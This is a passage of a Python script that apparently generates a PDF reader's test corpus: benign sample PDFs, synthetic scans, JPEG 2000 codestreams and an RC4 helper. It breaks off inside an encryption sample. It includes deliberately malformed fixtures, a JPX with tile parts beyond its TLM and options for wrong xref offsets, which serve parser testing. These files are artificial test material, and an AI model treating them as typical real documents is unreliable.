#!/usr/bin/env python3
"""Generates the PDF test corpus (QA-01) using only the Python standard library.

    python tests/corpus/generate.py            # committed files + manifest.json
    python tests/corpus/generate.py --large    # also on-demand files into large/output/

Output is byte-for-byte reproducible on any platform and Python 3.9+: no compression, no
randomness and no timestamps in committed files. CI regenerates the corpus and fails when it
differs from what is committed.

Every malicious sample only *declares* a dangerous action. Targets are `.invalid` domains
(RFC 2606, never resolvable) or programs that do not exist. No sample contains an exploit.
"""

from __future__ import annotations

import argparse
import hashlib
import hmac
import json
import random
import struct
import sys
import zlib
from dataclasses import dataclass, field
from pathlib import Path

ROOT = Path(__file__).resolve().parent
LARGE_OUTPUT = ROOT / "large" / "output"

LETTER = (612, 792)
A4 = (595, 842)
A3_LANDSCAPE = (1191, 842)
A0 = (2384, 3370)


# --------------------------------------------------------------------------- PDF writer


def pdf_string(text: str) -> str:
    """A literal string for ASCII text, with the PDF escapes."""
    escaped = text.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)")
    return f"({escaped})"


def hex_string(data: bytes) -> str:
    return f"<{data.hex().upper()}>"


def utf16_hex(text: str) -> str:
    return hex_string(b"\xfe\xff" + text.encode("utf-16-be"))


class Pdf:
    """Minimal writer: numbered objects, classic xref table, deterministic output."""

    def __init__(self) -> None:
        self.objects: list[bytes | None] = []

    def reserve(self) -> int:
        self.objects.append(None)
        return len(self.objects)

    def set(self, num: int, body: str | bytes) -> int:
        self.objects[num - 1] = body.encode("latin-1") if isinstance(body, str) else body
        return num

    def add(self, body: str | bytes) -> int:
        return self.set(self.reserve(), body)

    @staticmethod
    def stream(dictionary: str, data: bytes) -> bytes:
        head = f"<< {dictionary} /Length {len(data)} >>\nstream\n".encode("latin-1")
        return head + data + b"\nendstream"

    def add_stream(self, dictionary: str, data: bytes) -> int:
        return self.add(self.stream(dictionary, data))

    def build(self, root: int, *, doc_id: bytes, encrypt: int | None = None,
              xref_shift: int = 0, info: int | None = None, misplaced: int | None = None,
              leftover: tuple[int, str] | None = None) -> bytes:
        """`misplaced`: the object the xref gives a wrong place for. `leftover`: an older version of
        an object, later in the file than the one the xref points at."""
        out = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
        offsets = []
        for num, body in enumerate(self.objects, start=1):
            if body is None:
                raise ValueError(f"object {num} was reserved but never set")
            offsets.append(len(out))
            out += f"{num} 0 obj\n".encode("latin-1") + body + b"\nendobj\n"
        if misplaced is not None:
            offsets[misplaced - 1] += 7
        if leftover is not None:
            out += f"{leftover[0]} 0 obj\n{leftover[1]}\nendobj\n".encode("latin-1")
        xref_at = len(out)
        out += f"xref\n0 {len(offsets) + 1}\n".encode("latin-1")
        out += b"0000000000 65535 f \n"
        for offset in offsets:
            out += f"{offset + xref_shift:010d} 00000 n \n".encode("latin-1")
        trailer = f"/Size {len(offsets) + 1} /Root {root} 0 R /ID [{hex_string(doc_id)} {hex_string(doc_id)}]"
        if encrypt is not None:
            trailer += f" /Encrypt {encrypt} 0 R"
        if info is not None:
            trailer += f" /Info {info} 0 R"
        out += f"trailer\n<< {trailer} >>\nstartxref\n{xref_at}\n%%EOF\n".encode("latin-1")
        return bytes(out)


def doc_id(name: str) -> bytes:
    return hashlib.md5(name.encode("utf-8")).digest()


# --------------------------------------------------------------------------- page helpers


@dataclass
class Page:
    """Content for one page. `lines` are (x, y, size, text) drawn in Helvetica."""

    size: tuple[int, int] = LETTER
    lines: list[tuple[int, int, int, str]] = field(default_factory=list)
    extra_content: bytes = b""
    annots: list[int] = field(default_factory=list)
    extra: str = ""
    resources: str = ""
    fonts: str = ""


def text_ops(lines: list[tuple[int, int, int, str]]) -> bytes:
    ops = []
    for x, y, size, text in lines:
        ops.append(f"BT /F1 {size} Tf {x} {y} Td {pdf_string(text)} Tj ET")
    return ("\n".join(ops) + "\n").encode("latin-1") if ops else b""


class Document:
    """Builds a document with a page tree; callers add catalog entries and annotations."""

    def __init__(self, name: str) -> None:
        self.name = name
        self.pdf = Pdf()
        self.catalog = self.pdf.reserve()
        self.pages_root = self.pdf.reserve()
        self.font = self.pdf.add(
            "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>"
        )
        self.page_nums: list[int] = []
        self.catalog_extra = ""
        self.pages_extra = ""

    def reserve_pages(self, count: int) -> list[int]:
        """Reserve page object numbers so annotations can point at pages before they exist."""
        self.page_nums = [self.pdf.reserve() for _ in range(count)]
        return self.page_nums

    def set_page(self, index: int, page: Page) -> None:
        content = self.pdf.add_stream("", text_ops(page.lines) + page.extra_content)
        width, height = page.size
        annots = f" /Annots [{' '.join(f'{a} 0 R' for a in page.annots)}]" if page.annots else ""
        self.pdf.set(
            self.page_nums[index],
            f"<< /Type /Page /Parent {self.pages_root} 0 R /MediaBox [0 0 {width} {height}]"
            f" /Resources << /Font << /F1 {self.font} 0 R {page.fonts}>> {page.resources}>>"
            f" /Contents {content} 0 R{annots}{page.extra} >>",
        )

    def add_pages(self, pages: list[Page]) -> None:
        self.reserve_pages(len(pages))
        for index, page in enumerate(pages):
            self.set_page(index, page)

    def build(self, **kwargs) -> bytes:
        kids = " ".join(f"{n} 0 R" for n in self.page_nums)
        self.pdf.set(
            self.pages_root,
            f"<< /Type /Pages /Kids [{kids}] /Count {len(self.page_nums)}{self.pages_extra} >>",
        )
        self.pdf.set(self.catalog, f"<< /Type /Catalog /Pages {self.pages_root} 0 R{self.catalog_extra} >>")
        return self.pdf.build(self.catalog, doc_id=doc_id(self.name), **kwargs)


def link(doc: Document, rect: tuple[int, int, int, int], action: str) -> int:
    x0, y0, x1, y1 = rect
    return doc.pdf.add(
        f"<< /Type /Annot /Subtype /Link /Rect [{x0} {y0} {x1} {y1}] /Border [0 0 0] /A << {action} >> >>"
    )


def single_page_doc(name: str, lines: list[tuple[int, int, int, str]], **page_kwargs) -> Document:
    doc = Document(name)
    doc.add_pages([Page(lines=lines, **page_kwargs)])
    return doc


def link_sample(name: str, label: str, action: str) -> bytes:
    """One page with visible text and a link annotation carrying `action`."""
    doc = Document(name)
    doc.reserve_pages(1)
    annot = link(doc, (72, 690, 540, 712), action)
    doc.set_page(0, Page(lines=[(72, 740, 14, name), (72, 696, 12, label)], annots=[annot]))
    return doc.build()


def uri_action(uri: bytes) -> str:
    return f"/S /URI /URI {hex_string(uri)}"


# --------------------------------------------------------------------------- benign


def benign_single_page() -> bytes:
    return single_page_doc("single-page", [(72, 720, 24, "Hello, PDF Reader.")]).build()


def benign_multi_page() -> bytes:
    doc = Document("multi-page-10")
    pages = []
    for n in range(1, 11):
        lines = [(72, 720, 24, f"Page {n} of 10")]
        if n == 7:
            lines.append((72, 680, 14, "The search keyword needle appears only on page 7."))
        pages.append(Page(lines=lines))
    doc.add_pages(pages)
    return doc.build()


def benign_page_labels_styles() -> bytes:
    doc = Document("page-labels-styles")
    pages = []
    for n in range(1, 11):
        pages.append(Page(lines=[(72, 720, 24, f"Page {n} of 10")]))
    doc.add_pages(pages)
    labels = doc.pdf.add(
        "<< /Nums [ 0 << /S /r >> 4 << /S /D /St 1 >> 8 << /S /D /P (A-) /St 1 >> ] >>"
    )
    doc.catalog_extra = f" /PageLabels {labels} 0 R"
    return doc.build()


CJK_TEXT = "隱私優先的 PDF 閱讀器"


def add_cjk_font(doc: Document, text: str) -> int:
    """A font that is not embedded, with a /ToUnicode for the letters of `text` (UTF-16BE codes)."""
    codes = sorted({ord(ch) for ch in text})
    bfchars = "\n".join(f"<{c:04X}> <{c:04X}>" for c in codes)
    to_unicode = (
        "/CIDInit /ProcSet findresource begin\n12 dict begin\nbegincmap\n"
        "/CIDSystemInfo << /Registry (Adobe) /Ordering (UCS) /Supplement 0 >> def\n"
        "/CMapName /Adobe-Identity-UCS def\n/CMapType 2 def\n"
        "1 begincodespacerange\n<0000> <FFFF>\nendcodespacerange\n"
        f"{len(codes)} beginbfchar\n{bfchars}\nendbfchar\n"
        "endcmap\nCMapName currentdict /CMap defineresource pop\nend\nend\n"
    ).encode("latin-1")
    cmap = doc.pdf.add_stream("", to_unicode)
    descriptor = doc.pdf.add(
        "<< /Type /FontDescriptor /FontName /MingLiU /Flags 6 /FontBBox [0 -200 1000 900]"
        " /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 880 /StemV 93 >>"
    )
    cid_font = doc.pdf.add(
        "<< /Type /Font /Subtype /CIDFontType0 /BaseFont /MingLiU"
        " /CIDSystemInfo << /Registry (Adobe) /Ordering (CNS1) /Supplement 0 >>"
        f" /FontDescriptor {descriptor} 0 R >>"
    )
    return doc.pdf.add(
        "<< /Type /Font /Subtype /Type0 /BaseFont /MingLiU /Encoding /UniCNS-UCS2-H"
        f" /DescendantFonts [{cid_font} 0 R] /ToUnicode {cmap} 0 R >>"
    )


def benign_mixed_text() -> bytes:
    doc = Document("mixed-text-zh-en")
    cjk_font = add_cjk_font(doc, CJK_TEXT)
    cjk_ops = f"BT /F2 20 Tf 72 660 Td <{CJK_TEXT.encode('utf-16-be').hex().upper()}> Tj ET\n"
    doc.add_pages([
        Page(
            lines=[(72, 720, 20, "Privacy-first PDF Reader")],
            extra_content=cjk_ops.encode("latin-1"),
            fonts=f"/F2 {cjk_font} 0 R ",
        )
    ])
    return doc.build()


OUTLINE = [
    # (title, depth, page index)
    ("Chapter 1", 0, 0),
    ("Section 1.1", 1, 1),
    ("Subsection 1.1.1", 2, 2),
    ("Chapter 2", 0, 3),
    ("Section 2.1", 1, 4),
    ("Appendix", 0, 5),
]


def add_outline(doc: Document, entries: list[tuple[str, int, int]]) -> int:
    """Adds a nested outline from a pre-order (title, depth, page) list; returns its root."""
    root = doc.pdf.reserve()
    nums = [doc.pdf.reserve() for _ in entries]
    parents: list[int] = []
    children: dict[int, list[int]] = {root: []}
    for i, (_, depth, _) in enumerate(entries):
        del parents[depth:]
        parent = nums[parents[-1]] if parents else root
        children.setdefault(parent, []).append(i)
        parents.append(i)
    for parent, kids in children.items():
        for k, i in enumerate(kids):
            title, _, page_index = entries[i]
            links = f" /Parent {parent} 0 R"
            if k > 0:
                links += f" /Prev {nums[kids[k - 1]]} 0 R"
            if k + 1 < len(kids):
                links += f" /Next {nums[kids[k + 1]]} 0 R"
            own = children.get(nums[i], [])
            if own:
                links += f" /First {nums[own[0]]} 0 R /Last {nums[own[-1]]} 0 R /Count {len(own)}"
            dest = f"/Dest [{doc.page_nums[page_index]} 0 R /Fit]"
            doc.pdf.set(nums[i], f"<< /Title {pdf_string(title)}{links} {dest} >>")
    top = children[root]
    doc.pdf.set(
        root,
        f"<< /Type /Outlines /First {nums[top[0]]} 0 R /Last {nums[top[-1]]} 0 R /Count {len(top)} >>",
    )
    return root


def benign_outline() -> bytes:
    doc = Document("outline-3-levels")
    doc.reserve_pages(len(OUTLINE))
    for i, (title, _, _) in enumerate(OUTLINE):
        doc.set_page(i, Page(lines=[(72, 720, 24, title)]))
    outline = add_outline(doc, OUTLINE)
    doc.catalog_extra = f" /Outlines {outline} 0 R /PageMode /UseOutlines"
    return doc.build()


def benign_internal_links() -> bytes:
    doc = Document("internal-links")
    doc.reserve_pages(3)
    to_three = doc.pdf.add(
        f"<< /Type /Annot /Subtype /Link /Rect [72 690 300 712] /Border [0 0 0]"
        f" /Dest [{doc.page_nums[2]} 0 R /XYZ 72 720 0] >>"
    )
    to_two = link(doc, (72, 650, 300, 672), f"/S /GoTo /D [{doc.page_nums[1]} 0 R /Fit]")
    doc.set_page(0, Page(
        lines=[(72, 740, 14, "internal-links"), (72, 696, 12, "Go to page 3 (Dest)"),
               (72, 656, 12, "Go to page 2 (GoTo action)")],
        annots=[to_three, to_two],
    ))
    doc.set_page(1, Page(lines=[(72, 720, 24, "Page 2")]))
    doc.set_page(2, Page(lines=[(72, 720, 24, "Page 3")]))
    return doc.build()


def benign_external_link() -> bytes:
    return link_sample("external-https-link", "https://example.invalid/docs",
                       uri_action(b"https://example.invalid/docs"))


def benign_rotated() -> bytes:
    doc = Document("rotated-page")
    doc.add_pages([
        Page(lines=[(72, 720, 24, "Page 1: not rotated")]),
        Page(lines=[(72, 720, 24, "Page 2: /Rotate 90")], extra=" /Rotate 90"),
    ])
    return doc.build()


def benign_page_sizes() -> bytes:
    doc = Document("mixed-page-sizes")
    doc.add_pages([
        Page(size=A4, lines=[(72, 760, 20, "A4 portrait")]),
        Page(size=LETTER, lines=[(72, 720, 20, "US Letter portrait")]),
        Page(size=A3_LANDSCAPE, lines=[(72, 760, 20, "A3 landscape")]),
        Page(size=(200, 200), lines=[(20, 100, 12, "200 x 200 pt")]),
    ])
    return doc.build()


def gradient_rgb(width: int, height: int) -> bytes:
    data = bytearray()
    for y in range(height):
        for x in range(width):
            data += bytes((x * 255 // (width - 1), y * 255 // (height - 1), 128))
    return bytes(data)


def benign_image_only() -> bytes:
    doc = Document("image-only")
    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceRGB /BitsPerComponent 8",
        gradient_rgb(64, 64),
    )
    doc.add_pages([Page(
        extra_content=b"q 468 0 0 648 72 72 cm /Im1 Do Q\n",
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


# --------------------------------------------------------------------------- JPEG 2000 (JPX)


def make_jpx_codestream(*, two_tiles: bool = False, extra_tile_parts: bool = False) -> bytes:
    """Handcrafted raw JPEG 2000 (J2K) codestream (ITU-T T.800 / ISO/IEC 15444-1).

    Uses a single component (8-bit grayscale), single quality layer, 0 decomposition
    levels (1 resolution level) and empty packets (0x00) with no code-blocks, which
    reconstructs a solid mid-gray image (DC level shift 128).
    """
    soc = b"\xff\x4f"
    if not two_tiles:
        siz = (
            b"\xff\x51\x00\x29\x00\x00"
            b"\x00\x00\x00\x80\x00\x00\x00\x40"  # 128 x 64
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # X0=0, Y0=0
            b"\x00\x00\x00\x80\x00\x00\x00\x40"  # XTsiz=128, YTsiz=64 (1 tile)
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # XT0=0, YT0=0
            b"\x00\x01\x07\x01\x01"              # 1 component, 8-bit unsigned, sub 1x1
        )
    else:
        siz = (
            b"\xff\x51\x00\x29\x00\x00"
            b"\x00\x00\x00\x80\x00\x00\x00\x40"  # 128 x 64
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # X0=0, Y0=0
            b"\x00\x00\x00\x40\x00\x00\x00\x40"  # XTsiz=64, YTsiz=64 (2 tiles)
            b"\x00\x00\x00\x00\x00\x00\x00\x00"  # XT0=0, YT0=0
            b"\x00\x01\x07\x01\x01"              # 1 component, 8-bit unsigned, sub 1x1
        )
    cod = b"\xff\x52\x00\x0c\x00\x00\x00\x01\x00\x00\x04\x04\x00\x01"
    qcd = b"\xff\x5c\x00\x04\x40\x40"
    if not extra_tile_parts:
        sot = b"\xff\x90\x00\x0a\x00\x00\x00\x00\x00\x0f\x00\x01"
        sod = b"\xff\x93\x00"
        return soc + siz + cod + qcd + sot + sod + b"\xff\xd9"

    # TLM marker listing 2 tile-parts: 1 for tile 0 and 1 for tile 1 (#539, #554).
    # Ltlm=10, Ztlm=0, Stlm=0x10 (ST=1: 1-byte tile index; SP=0: 2-byte tile-part length)
    tlm = b"\xff\x55\x00\x0a\x00\x10\x00\x00\x0f\x01\x00\x0f"
    # Tile 0 has 3 tile-parts: TPsot = 0, 1, 2. Each SOT declares TNsot = 0.
    t0_p0 = b"\xff\x90\x00\x0a\x00\x00\x00\x00\x00\x0f\x00\x00\xff\x93\x00"
    t0_p1 = b"\xff\x90\x00\x0a\x00\x00\x00\x00\x00\x0f\x01\x00\xff\x93\x00"
    t0_p2 = b"\xff\x90\x00\x0a\x00\x00\x00\x00\x00\x0f\x02\x00\xff\x93\x00"
    # Tile 1 has 1 tile-part: TPsot = 0, TNsot = 0.
    t1_p0 = b"\xff\x90\x00\x0a\x00\x01\x00\x00\x00\x0f\x00\x00\xff\x93\x00"
    return soc + siz + cod + qcd + tlm + t0_p0 + t0_p1 + t0_p2 + t1_p0 + b"\xff\xd9"


def benign_jpx_image() -> bytes:
    doc = Document("jpx-image")
    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 128 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /JPXDecode",
        make_jpx_codestream(),
    )
    doc.add_pages([Page(
        extra_content=b"q 256 0 0 128 72 72 cm /Im1 Do Q\n",
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def malformed_jpx_tile_parts_beyond_tlm() -> bytes:
    doc = Document("jpx-tile-parts-beyond-tlm")
    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 128 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /JPXDecode",
        make_jpx_codestream(two_tiles=True, extra_tile_parts=True),
    )
    doc.add_pages([Page(
        extra_content=b"q 256 0 0 128 72 72 cm /Im1 Do Q\n",
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


# --------------------------------------------------------------------------- a scanned page

# The letters of the scanned sample, 5 x 7 cells each, drawn for this corpus: no font and no
# image is read, so the sample is a picture of text and nothing else.
SCAN_GLYPHS = {
    " ": ("00000", "00000", "00000", "00000", "00000", "00000", "00000"),
    "A": ("01110", "10001", "10001", "11111", "10001", "10001", "10001"),
    "C": ("01110", "10001", "10000", "10000", "10000", "10001", "01110"),
    "E": ("11111", "10000", "10000", "11110", "10000", "10000", "11111"),
    "F": ("11111", "10000", "10000", "11110", "10000", "10000", "10000"),
    "I": ("01110", "00100", "00100", "00100", "00100", "00100", "01110"),
    "P": ("11110", "10001", "10001", "11110", "10000", "10000", "10000"),
    "R": ("11110", "10001", "10001", "11110", "10100", "10010", "10001"),
    "S": ("01111", "10000", "10000", "01110", "00001", "00001", "11110"),
    "T": ("11111", "00100", "00100", "00100", "00100", "00100", "00100"),
    "V": ("10001", "10001", "10001", "10001", "10001", "01010", "00100"),
    "Y": ("10001", "10001", "01010", "00100", "00100", "00100", "00100"),
}


def run_length_encode(data: bytes) -> bytes:
    """PDF's RunLengthDecode (ISO 32000-1, 7.4.5): runs of 2 to 128 equal bytes, and the others as they are."""
    out = bytearray()
    literal = bytearray()

    def flush() -> None:
        if literal:
            out.append(len(literal) - 1)
            out.extend(literal)
            literal.clear()

    i = 0
    while i < len(data):
        run = 1
        while i + run < len(data) and run < 128 and data[i + run] == data[i]:
            run += 1
        if run >= 2:
            flush()
            out.append(257 - run)
            out.append(data[i])
            i += run
        else:
            literal.append(data[i])
            if len(literal) == 128:
                flush()
            i += 1
    flush()
    out.append(128)
    return bytes(out)


def draw_scan_text(rows: list, text: str, *, x: int, top: int, cell: int) -> None:
    """Draws `text` in SCAN_GLYPHS into the 1-bit `rows` (0 is black), its top left corner at `x`, `top`."""
    for index, letter in enumerate(text):
        left = x + index * 6 * cell
        for glyph_row, bits in enumerate(SCAN_GLYPHS[letter]):
            for glyph_column, bit in enumerate(bits):
                if bit != "1":
                    continue
                for dy in range(cell):
                    row = rows[top + glyph_row * cell + dy]
                    for dx in range(cell):
                        column = left + glyph_column * cell + dx
                        row[column // 8] &= ~(0x80 >> (column % 8)) & 255


def scan_image(
    lines: list[str],
    *,
    width: int,
    height: int,
    cell: int,
    x: int,
    y: int,
    leading: int,
    skew_degrees: float = 0.0,
    noise_dots: int = 0,
    noise_seed: int = 42,
) -> bytes:
    """A 1-bit grey picture (0 is black, rows padded to whole bytes) of `lines` in SCAN_GLYPHS."""
    row_bytes = (width + 7) // 8
    rows = [bytearray(bytes([255]) * row_bytes) for _ in range(height)]
    for line_number, text in enumerate(lines):
        draw_scan_text(rows, text, x=x, top=y + line_number * leading, cell=cell)

    if skew_degrees != 0.0:
        import math
        rad = math.radians(skew_degrees)
        cos_a = math.cos(rad)
        sin_a = math.sin(rad)
        cx, cy = width / 2.0, height / 2.0
        min_src_x, max_src_x = x - 10, x + max(len(l) for l in lines) * 6 * cell + 10
        min_src_y, max_src_y = y - 10, y + len(lines) * leading + 10
        corners = [
            (min_src_x, min_src_y),
            (max_src_x, min_src_y),
            (max_src_x, max_src_y),
            (min_src_x, max_src_y),
        ]
        rot_corners = [
            (cx + (px - cx) * cos_a - (py - cy) * sin_a, cy + (px - cx) * sin_a + (py - cy) * cos_a)
            for px, py in corners
        ]
        min_ry = max(0, int(math.floor(min(ry for _, ry in rot_corners))) - 5)
        max_ry = min(height, int(math.ceil(max(ry for _, ry in rot_corners))) + 5)
        min_rx = max(0, int(math.floor(min(rx for rx, _ in rot_corners))) - 5)
        max_rx = min(width, int(math.ceil(max(rx for rx, _ in rot_corners))) + 5)

        rot_rows = [bytearray(bytes([255]) * row_bytes) for _ in range(height)]
        for ry in range(min_ry, max_ry):
            out_row = rot_rows[ry]
            for rx in range(min_rx, max_rx):
                src_x = int(round(cx + (rx - cx) * cos_a + (ry - cy) * sin_a))
                src_y = int(round(cy - (rx - cx) * sin_a + (ry - cy) * cos_a))
                if 0 <= src_y < height and 0 <= src_x < width:
                    if not (rows[src_y][src_x // 8] & (0x80 >> (src_x % 8))):
                        out_row[rx // 8] &= ~(0x80 >> (rx % 8)) & 255
        rows = rot_rows

    if noise_dots > 0:
        rng = random.Random(noise_seed)
        for _ in range(noise_dots):
            nx = rng.randint(2, width - 3)
            ny = rng.randint(2, height - 3)
            all_white = True
            for dy in (-1, 0, 1):
                for dx in (-1, 0, 1):
                    if not (rows[ny + dy][(nx + dx) // 8] & (0x80 >> ((nx + dx) % 8))):
                        all_white = False
                        break
                if not all_white:
                    break
            if all_white:
                rows[ny][nx // 8] &= ~(0x80 >> (nx % 8)) & 255

    return b"".join(bytes(row) for row in rows)


SCANNED_LINES = ["PRIVACY FIRST", "SECRET PAPER"]


def benign_scanned_text() -> bytes:
    doc = Document("scanned-text")
    width, height = 1224, 1584  # a Letter page at 144 dpi
    image = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Image /Width {width} /Height {height} /ColorSpace /DeviceGray "
        "/BitsPerComponent 1 /Filter /RunLengthDecode",
        run_length_encode(scan_image(SCANNED_LINES, width=width, height=height, cell=7, x=100, y=300, leading=140)),
    )
    doc.add_pages([Page(
        extra_content=b"q 612 0 0 792 0 0 cm /Im1 Do Q" + bytes([10]),
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


# A scanned page in two columns under a title, two paragraphs of four lines in each column (ADR
# 0040, #855): the title in larger letters, and a wide gap between the columns. A paragraph starts
# with an indented line and no gap above it, so only Tesseract's paragraph starts can tell two
# paragraphs of a column apart. Read in order, it is the title, then the left column, then the
# right one.
SCANNED_COLUMNS_TITLE = "FIFTY CITIES"
SCANNED_COLUMNS = [
    [["FIRST STEP", "IS PRIVACY", "SAFE SPACE", "IS FREE"],
     ["CREATE A", "SAFE CITY", "SEE TREES", "AT REST"]],
    [["SECRET", "PAPERS", "STAY SAFE", "IF PRIVATE"],
     ["FAST CITY", "TRAFFIC", "IS VAST", "EASY PACE"]],
]


def benign_scanned_two_columns() -> bytes:
    doc = Document("scanned-two-columns")
    width, height = 1224, 1584  # a Letter page at 144 dpi
    rows = [bytearray(bytes([255]) * ((width + 7) // 8)) for _ in range(height)]
    draw_scan_text(rows, SCANNED_COLUMNS_TITLE, x=80, top=120, cell=10)
    for column, x in zip(SCANNED_COLUMNS, (60, 760)):
        top = 330
        for paragraph in column:
            for number, line in enumerate(paragraph):
                draw_scan_text(rows, line, x=x + (42 if number == 0 else 0), top=top, cell=7)
                top += 80
    image = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Image /Width {width} /Height {height} /ColorSpace /DeviceGray "
        "/BitsPerComponent 1 /Filter /RunLengthDecode",
        run_length_encode(b"".join(bytes(row) for row in rows)),
    )
    doc.add_pages([Page(
        extra_content=b"q 612 0 0 792 0 0 cm /Im1 Do Q" + bytes([10]),
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def benign_scanned_skew_2() -> bytes:
    doc = Document("scanned-skew-2")
    width, height = 1224, 1584
    image = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Image /Width {width} /Height {height} /ColorSpace /DeviceGray "
        "/BitsPerComponent 1 /Filter /RunLengthDecode",
        run_length_encode(scan_image(SCANNED_LINES, width=width, height=height, cell=7, x=100, y=300, leading=140, skew_degrees=2.0)),
    )
    doc.add_pages([Page(
        extra_content=b"q 612 0 0 792 0 0 cm /Im1 Do Q" + bytes([10]),
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def benign_scanned_skew_5() -> bytes:
    doc = Document("scanned-skew-5")
    width, height = 1224, 1584
    image = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Image /Width {width} /Height {height} /ColorSpace /DeviceGray "
        "/BitsPerComponent 1 /Filter /RunLengthDecode",
        run_length_encode(scan_image(SCANNED_LINES, width=width, height=height, cell=7, x=100, y=300, leading=140, skew_degrees=5.0)),
    )
    doc.add_pages([Page(
        extra_content=b"q 612 0 0 792 0 0 cm /Im1 Do Q" + bytes([10]),
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def benign_scanned_skew_10() -> bytes:
    doc = Document("scanned-skew-10")
    width, height = 1224, 1584
    image = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Image /Width {width} /Height {height} /ColorSpace /DeviceGray "
        "/BitsPerComponent 1 /Filter /RunLengthDecode",
        run_length_encode(scan_image(SCANNED_LINES, width=width, height=height, cell=7, x=100, y=300, leading=140, skew_degrees=10.0)),
    )
    doc.add_pages([Page(
        extra_content=b"q 612 0 0 792 0 0 cm /Im1 Do Q" + bytes([10]),
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def benign_scanned_noisy() -> bytes:
    doc = Document("scanned-noisy")
    width, height = 1224, 1584
    image = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Image /Width {width} /Height {height} /ColorSpace /DeviceGray "
        "/BitsPerComponent 1 /Filter /RunLengthDecode",
        run_length_encode(scan_image(SCANNED_LINES, width=width, height=height, cell=7, x=100, y=300, leading=140, noise_dots=1500, noise_seed=596)),
    )
    doc.add_pages([Page(
        extra_content=b"q 612 0 0 792 0 0 cm /Im1 Do Q" + bytes([10]),
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


SCANNED_LAYER_JPEG_LINES = ["Invoice 2026", "Total due 100"]


def benign_scanned_text_layer_jpeg() -> bytes:
    """Beige-paper JPEG scan (8x8 DC blocks) with an aligned 3 Tr Helvetica text layer (#751)."""
    doc = Document("scanned-text-layer-jpeg")
    width, height = 1224, 1584  # 612 x 792 pt at 144 dpi (2 px/pt; multiples of 8)
    paper = (240, 232, 212)
    ink = (32, 28, 24)

    def pixel(x: int, y: int) -> tuple[int, int, int]:
        # Line 1 ("Invoice 2026" at PDF y=680, 20 Tf): page y ~ 97.6..116.1 -> px y 200..224, x 144..368
        if 200 <= y < 224 and 144 <= x < 368 and ((x - 144) // 8) % 2 == 0:
            return ink
        # Line 2 ("Total due 100" at PDF y=600, 20 Tf): page y ~ 177.6..196.1 -> px y 360..384, x 144..384
        if 360 <= y < 384 and 144 <= x < 384 and ((x - 144) // 8) % 2 == 0:
            return ink
        return paper

    image = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Image /Width {width} /Height {height} "
        "/ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode",
        dc_only_jpeg(width, height, pixel),
    )
    content = (
        b"q 612 0 0 792 0 0 cm /Im1 Do Q\n"
        b"BT /F1 20 Tf 3 Tr 72 680 Td (Invoice 2026) Tj ET\n"
        b"BT /F1 20 Tf 3 Tr 72 600 Td (Total due 100) Tj ET\n"
    )
    doc.add_pages([Page(
        extra_content=content,
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


def benign_scanned_text_layer_1bit() -> bytes:
    """1-bit Flate monochrome scan with an aligned 3 Tr Helvetica text layer (#751)."""
    doc = Document("scanned-text-layer-1bit")
    width, height = 1224, 1584  # 612 x 792 pt at 144 dpi (2 px/pt)
    raw = scan_image(SCANNED_LINES, width=width, height=height, cell=4, x=144, y=200, leading=160)
    image = doc.pdf.add_stream(
        f"/Type /XObject /Subtype /Image /Width {width} /Height {height} "
        "/ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /FlateDecode",
        zlib_stored(raw),
    )
    content = (
        b"q 612 0 0 792 0 0 cm /Im1 Do Q\n"
        b"BT /F1 21 Tf 3 Tr 72 678 Td (PRIVACY FIRST) Tj ET\n"
        b"BT /F1 21 Tf 3 Tr 72 598 Td (SECRET PAPER) Tj ET\n"
    )
    doc.add_pages([Page(
        extra_content=content,
        resources=f"/XObject << /Im1 {image} 0 R >> ",
    )])
    return doc.build()


# RC4 and the standard security handler, revision 2 (PDF 1.7, 7.6.3). The AES-256 handler
# (revision 6) and signatures follow below, also with the standard library only (QA-04).
PASSWORD_PADDING = bytes.fromhex(
    "28BF4E5E4E758A4164004E56FFFA01082E2E00B6D0683E802F0CA9FE6453697A"
)


def rc4(key: bytes, data: bytes) -> bytes:
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) % 256
        s[i], s[j] = s[j], s[i]
    out = bytearray()
    i = j = 0
    for byte in data:
        i = (i + 1) % 256
        j = (j + s[i]) % 256
        s[i], s[j] = s[j], s[i]
        out.append(byte ^ s[(s[i] + s[j]) % 256])
    return bytes(out)


def pad_password(password: str) -> bytes:
    return (password.encode("latin-1") + PASSWORD_PADDING)[:32]


def benign_encrypted() -> bytes:
    name = "encrypted-rc4-40"
    user_password, owner_password, permissions = "user", "owner", -44
    ident = doc_id(name)
